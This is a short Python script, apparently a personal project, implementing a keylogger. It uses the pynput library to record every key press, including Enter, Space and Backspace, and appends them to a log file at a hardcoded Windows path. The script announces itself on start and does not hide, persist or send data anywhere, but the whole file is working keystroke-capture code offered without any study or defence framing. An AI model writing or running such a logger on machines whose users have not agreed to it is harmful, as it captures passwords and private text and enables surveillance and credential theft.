import pynput.keyboard
import os
log_file_path = r"C:\Users\sebas\Downloads\keylog.txt"

def process_key_press(key):
    try:
        # Capture character keys
        current_key = str(key.char)
    except AttributeError:
        # Capture special keys (Space, Enter, etc.)
        if key == key.space:
            current_key = " [SPACE] "
        elif key == key.enter:
            current_key = " [ENTER]\n"
        elif key == key.backspace:
            current_key = " [BACKSPACE] "
        else:
            current_key = " [" + str(key) + "] "

    write_to_file(current_key)

def write_to_file(key_string):
    with open(log_file_path, "a") as f:
        f.write(key_string)

def start_logger():
    print(f"--- Keylogger Started ---")
    print(f"Logging to: {log_file_path}")
    print("Press Ctrl+C in this terminal to stop.")
    
    keyboard_listener = pynput.keyboard.Listener(on_press=process_key_press)
    with keyboard_listener:
        keyboard_listener.join()

if __name__ == "__main__":
    # Ensure the directory exists
    if not os.path.exists(r"C:\Users\sebas\Downloads"):
        os.makedirs(r"C:\Users\sebas\Downloads")
        
    start_logger()